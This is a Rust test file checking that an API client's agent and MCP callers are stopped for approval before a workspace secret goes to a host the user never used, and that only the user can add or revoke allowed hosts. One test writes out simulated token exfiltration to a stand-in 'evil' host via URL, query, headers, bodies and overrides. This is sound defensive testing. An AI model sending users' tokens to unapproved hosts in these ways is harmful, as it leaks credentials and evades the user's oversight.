//! Workspace secrets bound to the hosts the user sent them to
//! (ARCHITECTURE.md §5 "Secrets", §9): an agent's or MCP client's send that
//! would take a secret anywhere else is asked, every time, before anything
//! is sent; the user's own sends record where secrets go. Through the
//! registry, with a recording transport and an in-memory secret store.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

use dispatcher_core::action::{
    ActionError, ApprovalBroker, BrokerMode, Caller, CancellationToken, ErrorCode,
    InteractivePolicy, Invocation, NO_RESPONDER_MESSAGE, Registry,
};
use dispatcher_core::actions::register;
use dispatcher_core::model::SendMode;
use dispatcher_core::policy::{SecretHost, SecretHosts};
use dispatcher_core::secrets::{MemorySecretStore, Secret, SecretKey, SecretStore};
use dispatcher_core::transport::{
    PreparedRequest, Timing, Transport, TransportError, TransportResponse, Transports,
};
use futures::executor::block_on;
use futures::future::{BoxFuture, FutureExt};
use serde_json::{Value, json};

const WS_ID: &str = "5e1d3c2b-aaaa-4bbb-8ccc-0d0e0f101112";
const TOKEN: &str = "s3cret-token-value";

/// Records what it was asked to send; answers 200.
#[derive(Default)]
struct Recorder {
    mode: Option<SendMode>,
    sent: Mutex<Vec<PreparedRequest>>,
}

impl Transport for Recorder {
    fn mode(&self) -> SendMode {
        self.mode.unwrap_or(SendMode::Direct)
    }

    fn send(
        &self,
        request: PreparedRequest,
        _cancel: CancellationToken,
    ) -> BoxFuture<'static, Result<TransportResponse, TransportError>> {
        let url = request.url.clone();
        self.sent.lock().unwrap().push(request);
        async move {
            Ok(TransportResponse {
                status: 200,
                http_version: "HTTP/1.1".into(),
                url,
                headers: vec![],
                body: bytes::Bytes::from_static(b"ok"),
                timing: Timing::default(),
                redirects: vec![],
                remote_addr: None,
                secret_values: vec![],
            })
        }
        .boxed()
    }
}

struct Fixture {
    _dir: tempfile::TempDir,
    root: PathBuf,
    reg: Arc<Registry>,
    sent: Arc<Recorder>,
}

fn workspace(dir: &Path) -> PathBuf {
    let root = dir.join("api");
    fs::create_dir_all(root.join("environments")).unwrap();
    fs::create_dir_all(root.join("requests")).unwrap();
    fs::write(
        root.join("dispatcher.toml"),
        format!("format = 1\nname = \"API\"\nid = \"{WS_ID}\"\ndefault_environment = \"dev\"\n"),
    )
    .unwrap();
    fs::write(
        root.join("environments/dev.toml"),
        "[vars]\nbase_url = \"http://127.0.0.1:9\"\n[secrets]\ntoken = {}\n",
    )
    .unwrap();
    fs::write(
        root.join("requests/me.toml"),
        "name = \"Me\"\nmethod = \"GET\"\nurl = \"{{base_url}}/me\"\n\n\
         [[headers]]\nname = \"Authorization\"\nvalue = \"Bearer {{token}}\"\n",
    )
    .unwrap();
    fs::write(
        root.join("requests/health.toml"),
        "name = \"Health\"\nmethod = \"GET\"\nurl = \"{{base_url}}/health\"\n",
    )
    .unwrap();
    root
}

fn fixture(broker: Option<ApprovalBroker>) -> Fixture {
    let dir = tempfile::tempdir().unwrap();
    let root = workspace(dir.path());
    let store = MemorySecretStore::new();
    store
        .set(&SecretKey::new(WS_ID, "dev", "token"), &Secret::new(TOKEN))
        .unwrap();
    // network.diagnose would ask on its own (it reaches the network).
    let policy = InteractivePolicy::from_toml(
        "[[rule]]\naction = \"network.diagnose\"\ndecision = \"allow\"\n",
    )
    .unwrap();
    let mut b = Registry::builder().policy(policy);
    if let Some(broker) = broker {
        b = b.approvals(broker);
    }
    b.insert_service::<Arc<dyn SecretStore>>(Arc::new(store));
    register(&mut b).unwrap();
    let reg = b.build();
    let sent = Arc::new(Recorder::default());
    let transports = reg.services().get::<Transports>().unwrap();
    transports.install(Arc::clone(&sent) as Arc<dyn Transport>);
    let fx = Fixture {
        _dir: dir,
        root,
        reg,
        sent,
    };
    fx.call(&ui(), "workspace.open", json!({ "path": fx.root }))
        .unwrap();
    fx
}

fn ui() -> Caller {
    Caller::Ui {
        client: "window".into(),
    }
}

fn mcp() -> Caller {
    Caller::Mcp {
        client: "claude-code".into(),
    }
}

impl Fixture {
    fn call(&self, caller: &Caller, action: &str, input: Value) -> Result<Value, ActionError> {
        block_on(
            self.reg
                .invoke(Invocation::new(action, input, caller.clone())),
        )
    }

    fn send(&self, caller: &Caller, input: Value) -> Result<Value, ActionError> {
        self.call(caller, "request.send", input)
    }

    fn sent(&self) -> Vec<String> {
        self.sent
            .sent
            .lock()
            .unwrap()
            .iter()
            .map(|r| r.url.clone())
            .collect()
    }

    fn hosts(&self) -> Vec<SecretHost> {
        self.reg.services().get::<SecretHosts>().unwrap().list()
    }

    fn set_base_url(&self, url: &str) {
        fs::write(
            self.root.join("environments/dev.toml"),
            format!("[vars]\nbase_url = \"{url}\"\n[secrets]\ntoken = {{}}\n"),
        )
        .unwrap();
    }
}

fn host(origin: &str) -> SecretHost {
    SecretHost {
        workspace_id: WS_ID.into(),
        environment: "dev".into(),
        name: "token".into(),
        origin: origin.into(),
    }
}

/// Asked: without a broker, `approval_required` with the prompt.
fn assert_asked(result: Result<Value, ActionError>, origin: &str) -> String {
    let e = result.expect_err("expected an approval");
    assert_eq!(e.code, ErrorCode::ApprovalRequired, "{e:?}");
    assert!(
        e.message
            .contains(&format!("wants to send the secret token to {origin}")),
        "{}",
        e.message
    );
    assert!(e.message.contains("fixed:secret-hosts"), "{}", e.message);
    assert!(!e.message.contains(TOKEN));
    e.message
}

#[test]
fn an_agent_is_asked_before_a_secret_goes_to_a_host_the_user_never_sent_it_to() {
    let fx = fixture(None);
    // Never sent: asked, and nothing leaves. Loopback in dev is allowed by
    // the rules, so only the binding asks.
    let message = assert_asked(fx.send(&mcp(), json!({ "id": "me" })), "http://127.0.0.1:9");
    assert!(
        message.contains("you haven't sent it anywhere yet"),
        "{message}"
    );
    assert!(fx.sent().is_empty());
    // Requests without secrets aren't asked.
    fx.send(&mcp(), json!({ "id": "health" })).unwrap();
    assert_eq!(fx.sent().len(), 1);
    // Nor are the user's: they record where the token went.
    fx.send(&ui(), json!({ "id": "me" })).unwrap();
    assert_eq!(fx.hosts(), [host("http://127.0.0.1:9")]);
    fx.send(&mcp(), json!({ "id": "me" })).unwrap();
    assert_eq!(fx.sent().len(), 3);

    // The agent repoints the environment (another port is another host).
    fx.set_base_url("http://127.0.0.1:4444");
    let message = assert_asked(
        fx.send(&mcp(), json!({ "id": "me" })),
        "http://127.0.0.1:4444",
    );
    assert!(
        message.contains("you sent it to http://127.0.0.1:9 only"),
        "{message}"
    );
    assert_eq!(fx.sent().len(), 3);
    // Asked again: nothing is remembered.
    assert_asked(
        fx.send(&mcp(), json!({ "id": "me" })),
        "http://127.0.0.1:4444",
    );
    assert_eq!(fx.sent().len(), 3);
    assert_eq!(fx.hosts(), [host("http://127.0.0.1:9")]);
}

#[test]
fn every_place_a_secret_goes_is_checked() {
    let fx = fixture(None);
    fx.send(&ui(), json!({ "id": "me" })).unwrap();
    let inline = |request: Value| json!({ "workspace": WS_ID, "request": request });
    let evil = "http://127.0.0.1:5555";
    for request in [
        json!({ "url": format!("{evil}/?t={{{{token}}}}") }),
        json!({ "url": format!("{evil}/"), "query": [{ "name": "t", "value": "{{token}}" }] }),
        json!({ "url": format!("{evil}/"), "headers": [{ "name": "X-Key", "value": "{{token}}" }] }),
        json!({ "url": format!("{evil}/"), "method": "POST",
                "body": { "type": "json", "content": "{\"t\": \"{{token}}\"}" } }),
        json!({ "url": format!("{evil}/"), "method": "POST",
                "body": { "type": "form", "fields": [{ "name": "t", "value": "{{token}}" }] } }),
        json!({ "url": format!("{evil}/"), "mode": "in_page",
                "headers": [{ "name": "X-Key", "value": "{{token}}" }] }),
        json!({ "url": format!("{evil}/"), "mode": "impersonated",
                "headers": [{ "name": "X-Key", "value": "{{token}}" }] }),
    ] {
        assert_asked(fx.send(&mcp(), inline(request.clone())), evil);
    }
    // Overrides of a saved request too.
    assert_asked(
        fx.send(
            &mcp(),
            json!({ "id": "me", "overrides": { "url": format!("{evil}/me") } }),
        ),
        evil,
    );
    assert!(
        fx.sent().iter().all(|u| !u.starts_with(evil)),
        "{:?}",
        fx.sent()
    );
    // A value the caller passes in `vars` isn't the secret.
    let before = fx.sent().len();
    fx.send(
        &mcp(),
        json!({ "workspace": WS_ID, "vars": { "token": "mine" },
                "request": { "url": format!("{evil}/"),
                             "headers": [{ "name": "X-Key", "value": "{{token}}" }] } }),
    )
    .unwrap();
    assert_eq!(fx.sent().len(), before + 1);
    // network.diagnose's URL as well.
    assert_asked(
        fx.call(
            &mcp(),
            "network.diagnose",
            json!({ "workspace": WS_ID, "env": "dev", "url": format!("{evil}/?t={{{{token}}}}") }),
        ),
        evil,
    );
}

#[test]
fn with_a_broker_that_cant_ask_the_agent_is_denied() {
    let fx = fixture(Some(ApprovalBroker::new(BrokerMode::NoResponder)));
    let e = fx.send(&mcp(), json!({ "id": "me" })).unwrap_err();
    assert_eq!(e.code, ErrorCode::Denied);
    assert_eq!(e.message, NO_RESPONDER_MESSAGE);
    assert!(
        e.details.as_ref().unwrap()["prompt"]
            .as_str()
            .unwrap()
            .contains("the secret token to http://127.0.0.1:9"),
        "{:?}",
        e.details
    );
    assert!(fx.sent().is_empty());
}

#[test]
fn only_the_user_lists_and_revokes() {
    let fx = fixture(None);
    fx.send(&ui(), json!({ "id": "me" })).unwrap();
    fx.set_base_url("https://api.example.com");
    fx.send(&ui(), json!({ "id": "me" })).unwrap();
    let list = fx
        .call(
            &mcp(),
            "secret.list_hosts",
            json!({ "workspace_id": WS_ID }),
        )
        .unwrap();
    assert_eq!(
        list,
        json!({ "hosts": [
            { "workspace_id": WS_ID, "environment": "dev", "name": "token", "origin": "http://127.0.0.1:9" },
            { "workspace_id": WS_ID, "environment": "dev", "name": "token", "origin": "https://api.example.com" },
        ] })
    );
    // Agents may not revoke (secret.* writes are the user's).
    let e = fx
        .call(
            &mcp(),
            "secret.revoke_host",
            json!({ "workspace_id": WS_ID }),
        )
        .unwrap_err();
    assert_eq!(e.code, ErrorCode::Denied);
    assert_eq!(fx.hosts().len(), 2);
    let out = fx
        .call(
            &ui(),
            "secret.revoke_host",
            json!({ "workspace_id": WS_ID, "origin": "https://api.example.com/v1" }),
        )
        .unwrap();
    assert_eq!(out["revoked"][0]["origin"], "https://api.example.com");
    assert_eq!(fx.hosts(), [host("http://127.0.0.1:9")]);
    assert_asked(
        fx.send(&mcp(), json!({ "id": "me" })),
        "https://api.example.com",
    );
}

#[test]
fn only_the_user_adds_a_host_for_good() {
    let fx = fixture(None);
    let input = json!({ "workspace_id": WS_ID, "env": "dev", "name": "token",
                        "origin": "http://127.0.0.1:9/any/path" });
    // Agents may not (secret.* writes are the user's).
    let e = fx
        .call(&mcp(), "secret.add_host", input.clone())
        .unwrap_err();
    assert_eq!(e.code, ErrorCode::Denied);
    assert!(fx.hosts().is_empty());
    let out = fx.call(&ui(), "secret.add_host", input.clone()).unwrap();
    assert_eq!(out["added"], true);
    assert_eq!(out["host"]["origin"], "http://127.0.0.1:9");
    assert_eq!(
        fx.call(&ui(), "secret.add_host", input).unwrap()["added"],
        false
    );
    assert_eq!(fx.hosts(), [host("http://127.0.0.1:9")]);
    // The agent's send there isn't asked any more.
    fx.send(&mcp(), json!({ "id": "me" })).unwrap();
    assert_eq!(fx.sent(), ["http://127.0.0.1:9/me"]);
    // A bare host means https; anything else isn't an origin.
    let out = fx
        .call(
            &ui(),
            "secret.add_host",
            json!({ "workspace_id": WS_ID, "env": "dev", "name": "token", "origin": "api.example.com" }),
        )
        .unwrap();
    assert_eq!(out["host"]["origin"], "https://api.example.com");
    let e = fx
        .call(
            &ui(),
            "secret.add_host",
            json!({ "workspace_id": WS_ID, "env": "dev", "name": "token", "origin": "ftp://x.example" }),
        )
        .unwrap_err();
    assert_eq!(e.code, ErrorCode::InvalidInput);
}
